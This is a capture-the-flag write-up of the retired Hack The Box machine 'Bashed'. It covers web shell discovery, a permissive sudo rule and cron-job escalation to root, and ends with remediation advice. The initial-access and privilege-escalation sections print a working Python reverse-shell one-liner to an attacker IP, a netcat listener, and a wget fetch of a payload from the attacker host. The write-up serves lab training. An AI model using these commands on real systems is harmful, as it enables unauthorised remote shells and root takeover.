# Hack The Box — Bashed

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Linux (Ubuntu 16.04.2 LTS)
**Target IP:** 10.10.10.68
**Skills:** Web shell discovery via directory brute-forcing, misconfigured `sudo` (NOPASSWD), cron-job privilege escalation via a writable script owned by a different user
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Bashed exposes an Apache server hosting a developer blog that references a tool called `phpbash`. Directory brute-forcing reveals a `/dev` folder containing that tool's source, which doubles as a live PHP web shell with no authentication — giving an immediate foothold as `www-data`. From there, a misconfigured `sudo` rule allows switching to a second low-privilege user, `scriptmanager`, who owns a Python script that is silently executed by a root-owned cron job every minute. Overwriting that script with a reverse shell payload hands over a root shell once the cron job fires.

## Enumeration

### Nmap
Only two ports are open:

| Port | Service |
|------|---------|
| 80   | Apache httpd |
| 3283 | Apple Remote Desktop / net-assistant (unused in this chain) |

Port 80 is the only service that matters for this box; port 3283 is a red herring that doesn't factor into the attack path.

### Web / directory enumeration
Browsing to port 80 shows a simple developer blog. One of the posts discusses a project the author built called **phpbash** — a self-contained, dependency-free PHP web shell (its real-world source lives at `github.com/Arrexel/phpbash`). That name is the key clue: it tells you to go looking for the tool's source files on the server itself rather than treating the mention as incidental.

Directory brute-forcing (`gobuster`/`dirb` against the webroot) turns up a `/dev` directory — a classic "leftover development artifacts in production" finding. Browsing to it reveals an open directory listing containing `phpbash.php` (and `phpbash.min.php`), the exact tool the blog post referenced.

## Initial Access

**Technique: Unauthenticated web shell via exposed developer tooling**

Visiting `/dev/phpbash.php` in the browser loads a fully interactive, browser-based shell — no login, no session, nothing gating access. phpbash works by having the PHP script itself execute arbitrary shell commands passed to it from the page's JS frontend via AJAX requests, then streaming the output back; it's designed for convenience during development/pentesting demos, which is exactly why it's dangerous to leave on a live server. This gives command execution as the web server user (`www-data`) immediately — no exploitation of a CVE is required, just discovery of a tool that was never meant to ship to production.

From the web shell, a standard Python reverse shell upgrades the access to a proper interactive TTY on an attacker-controlled listener:

```bash
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.16.74",9001));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

```bash
nc -nlvp 9001
```

This is necessary because phpbash's own in-browser shell, while functional, is clumsy for anything beyond one-off commands (no job control, no easy file transfer, awkward for running `sudo -l` or interactive sub-shells) — pivoting to a real reverse shell over netcat is what makes the rest of the chain practical.

User flag: `/home/arrexel/user.txt` → `[REDACTED]`

## Privilege Escalation

**Technique: Misconfigured `sudo` rule chained with a cron job executing a world-writable-by-owner script as root**

Running `sudo -l` as `www-data` shows:

```
User www-data may run the following commands on bashed:
    (scriptmanager : scriptmanager) NOPASSWD: ALL
```

This means `www-data` can execute *any* command as the `scriptmanager` user with no password prompt — a far broader grant than this account should ever need. This is the first privilege boundary that gets crossed:

```bash
sudo -u scriptmanager /bin/bash
```

Spawning a proper PTY (`python -c 'import pty; pty.spawn("/bin/bash")'`) makes the resulting shell usable for interactive enumeration.

As `scriptmanager`, a directory owned by that user — `/scripts` — contains two files:

```
-rw-r--r-- 1 scriptmanager scriptmanager   58 Dec  4  2017 test.py
-rw-r--r-- 1 root          root            12 Feb  5 10:40 test.txt
```

`test.py` simply writes a fixed string into `test.txt`:

```python
f = open("test.txt", "w")
f.write("testing 123!")
f.close
```

The tell is in the ownership mismatch: `test.py` is writable by `scriptmanager`, but `test.txt` — the file it produces — is owned by **root**, and its modification time updates on a short, regular interval even with no one logged in to run it manually. That combination only makes sense if a **root-owned cron job** is invoking `test.py` on a schedule. Root never changes *how* it runs the script, only that it runs it — so whatever `test.py` contains at execution time, cron will execute as root, with no integrity check on the script's content.

Since `scriptmanager` owns `test.py`, it can simply be replaced with a reverse-shell payload:

```bash
python -m SimpleHTTPServer 1234   # serve the payload from the attacker box
```

```bash
wget http://10.10.16.74:1234/test.py -O /scripts/test.py   # pull it down to the writable path
```

```bash
nc -nlvp 9001   # catch the callback
```

Within roughly a minute, the cron job fires, executes the replaced `test.py` as root, and the reverse shell connects back — giving a root shell. This is a textbook **cron-job privilege escalation via an insecure script path**: the vulnerability isn't in `sudo`, Python, or cron individually, but in the combination of (a) a non-root user having write access to a script, and (b) root unconditionally trusting and executing that script's current contents on a timer.

Root flag: `/root/root.txt` → `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Unauthenticated web shell exposed | Developer tooling (`phpbash`) left in a world-readable `/dev` directory on a production host | Strip all development/debug artifacts before deployment; never ship interactive shells or admin tools to a public webroot |
| Overly permissive `sudo` rule | `www-data` granted `NOPASSWD: ALL` as `scriptmanager` with no command restriction | Scope `sudo` rules to the exact binaries/commands needed, never `ALL`, and require a password unless there's a strong operational reason not to |
| Cron-based privilege escalation | Root-owned cron job executes a script that a lower-privileged user can write to | Cron jobs running as root must only execute scripts in directories owned and writable exclusively by root; never let an unprivileged account control code that a privileged scheduler will run |

## Tools Used
- Nmap
- Gobuster / dirb (directory brute-forcing)
- phpbash (discovered web shell)
- Netcat
- Python (`SimpleHTTPServer`, reverse shell one-liners, `pty.spawn`)
